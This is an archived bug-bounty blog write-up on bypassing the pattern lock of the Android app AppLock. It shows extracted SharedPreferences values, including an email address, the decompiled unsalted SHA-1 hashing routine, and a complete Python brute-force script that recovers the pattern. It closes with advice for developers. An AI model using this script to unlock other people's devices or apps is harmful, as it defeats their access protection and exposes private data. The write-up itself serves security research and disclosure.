# Bypassing AppLock Pattern via Shared Preferences Analysis

- **Source URL:** https://medium.com/@youssefhussein212103168/bypassing-applock-pattern-via-shared-preferences-analysis-7bf1bb631dd3?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250501112329/https://medium.com/@youssefhussein212103168/bypassing-applock-pattern-via-shared-preferences-analysis-7bf1bb631dd3?source=rss------bug_bounty-5
- **Fetched:** 2026-12-15
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9172 (id 9172)
- **Method:** trafilatura readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Bypassing AppLock Pattern via Shared Preferences Analysis

# A Practical Approach to Cracking AppLock’s Pattern Using Python

# Introduction

AppLock is a popular Android application used to secure apps with a pattern lock. While analyzing an installation, I found that the lock pattern is stored in `SharedPreferences`. By reverse-engineering the encryption logic and using a Python brute-force script, I successfully recovered the pattern. Here’s how I did it.

# Step 1: Extracting SharedPreferences Data

While exploring the `shared_prefs` directory of the app, I found the following interesting values:

```
<string name="last_unlock_pkg">com.domobile.applock</string>
<string name="key_available_hider_folder">.MySecurityData</string>
<boolean name="auto_lock_settings_success" value="true" />
<int name="current_android_sdk_version" value="32" />
<string name="image_lock_pattern">tZksiPNGJOe1patHYxip95dBmXE=</string>
<string name="secure_email">ahmedelsayedzizo@abdo.com</string>
```
The most interesting field was **image\_lock\_pattern**

# Step 2: Reverse Engineering the Encryption Logic

I decompiled the APK using **JADX-GUI** and searched for `image_lock_pattern`. I found the following decryption function:

```
static byte[] m4692d(List list) {
    if (list == null) {
        return null;
    }
    int size = list.size();
    byte[] bArr = new byte[size];
    for (int i = 0; i < size; i++) {
        C1547f c1547f = (C1547f) list.get(i);
        bArr[i] = (byte) (c1547f.m4698b() + (c1547f.m4697a() * 3));
    }
    try {
        return MessageDigest.getInstance("SHA-1").digest(bArr);
    } catch (NoSuchAlgorithmException e) {
        return bArr;
    }
}
```
The function shows that:

1. The pattern is converted into a byte array.

2.A **SHA-1 hash** is generated.

3.The result is stored in Base64 format.

To crack the pattern, I needed to brute-force all possible combinations and match the SHA-1 hash.

# Step 3: Brute-Forcing the Pattern with Python

I wrote a Python script to generate all possible patterns and compute their SHA-1 hashes:

import itertools

import hashlib

import base64def get\_pattern\_bytes(pattern):

"""Convert a pattern (list of positions) into the byte format used in Java code."""

return bytes(\[(pos // 3) \* 3 + (pos % 3) for pos in pattern\])def sha1\_hash(data):

"""Compute SHA-1 hash of the given data."""

return hashlib.sha1(data).digest()def brute\_force\_pattern(target\_hash):

"""Try all possible patterns to find the correct one."""

target\_hash\_bytes = base64.b64decode(target\_hash)


# Generate all possible patterns (minimum length 4, max 9)

positions = list(range(9)) # 3x3 grid has positions 0 to 8

for length in range(4, 10):

for pattern in itertools.permutations(positions, length):

pattern\_bytes = get\_pattern\_bytes(pattern)

if sha1\_hash(pattern\_bytes) == target\_hash\_bytes:

return pattern # Found correct pattern


return None # If no pattern matches# Given Base64 SHA-1 hash

target\_hash = "tZksiPNGJOe1patHYxip95dBmXE="# Find the correct pattern

correct\_pattern = brute\_force\_pattern(target\_hash)

if correct\_pattern:

print(f"Correct pattern found: {correct\_pattern}")

else:

print("Pattern not found.")

# Step 4: Interpreting the Cracked Pattern

The script successfully found the correct pattern, which maps to the following **3x3 grid**:

```
0  1  2  
3  4  5  
6  7  8
```
The output of the script provided the exact positions of the drawn pattern.

# Conclusion

This analysis shows how **poor storage practices** can expose user security data. **Best practices for developers** include:

- Never storing security-sensitive information in `SharedPreferences`.
- Using a secure KeyStore for pattern encryption.
- Implementing a more secure hashing mechanism with salting.This technique can be extended to **other Android security apps** that store pattern locks improperly.

Let me know your thoughts in the comments! 🚀
